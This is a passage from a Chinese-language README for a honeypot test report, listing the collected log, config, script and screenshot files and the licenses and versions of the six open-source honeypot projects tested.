| `11-beelzebub-probe.log` / `12-beelzebub-events.jsonl` | Beelzebub 401 响应 / 5 行日志（2 启动 + 3 event） |
| `13-tamamo-probe.log` / `14-tamamo-events.log` / `14b-tamamo-webhook-events.jsonl` | tamamo 触发 / 7 条 slog 事件 / 7 条 webhook |
| `15-galah-probe.log` / `16-galah-events.jsonl` | Galah 4 类请求响应 / 事件日志（4 成功 = 3 llm + 1 cache，2 error） |
| `17-tamamo-generate-failed.log` | tamamo LLM generate 的真实失败日志（16 文件 + schema 报错 + 重试失败） |
| `18-ports-listening.txt` | 收尾前 8 个端口的 lsof（全部 127.0.0.1） |
| `configs/` | cowrie.cfg、opencanary.conf、beelzebub-core/beelzebub-http-401.yaml、tamamo-scenario/routes.json、galah-config.yaml |
| `scripts/` | 01_ssh_probe.py、02_webhook_receiver.py、04_honeymcp_demo.py |
| `honeypot_layer/` | honeypot_layer.py（自写蜜罐/蜜签层，可独立运行或接入 redblue-lab） |

**截图（`docs/honeypot-demo/shots/`）**：`01-hero-1440.png`、`02-verdicts-1440.png`、`03-tools-a-1440.png`、`04-tools-b-1440.png`、`05-best-practices-1440.png`、`06-redblue-1440.png`、`07-mobile-390.png`、`08-light-1440.png`、`demo.gif`、`verification.json`。

---

## 9. 许可与来源

- 本仓库新增内容（`docs/honeypot-demo/` 下的报告、自写蜜罐层、触发脚本、配置摘录、日志、HTML、截图）为**原创**，随项目许可；不含第三方源码。
- 实测的第三方项目（版本/许可）：
  - `cowrie/cowrie` 3.1.13 — BSD-3-Clause · https://github.com/cowrie/cowrie
  - `thinkst/opencanary` 0.9.10 — BSD-3-Clause · https://github.com/thinkst/opencanary
  - `barvhaim/HoneyMCP` 0.1.8 — Apache-2.0 · https://github.com/barvhaim/HoneyMCP
  - `beelzebub-labs/beelzebub` v3.10.3 — **GPL-3.0** · https://github.com/beelzebub-labs/beelzebub
  - `secmon-lab/tamamo` v0.2.0 — Apache-2.0 · https://github.com/secmon-lab/tamamo
  - `0x4D31/galah` v1.1.1 — Apache-2.0 · https://github.com/0x4D31/galah
- 关联调研（父任务）：[`docs/honeypot-survey/README.md`](../honeypot-survey/README.md)（T-20261224-004）；关联 [redblue-lab](../../redblue-lab/README.md)（T-20261224-002）与 [`docs/attack-agents-demo/README.md`](../attack-agents-demo/README.md)（T-20261224-001）。
- 实测日期：**2026-12-24（CST 01:15–02:05）**。
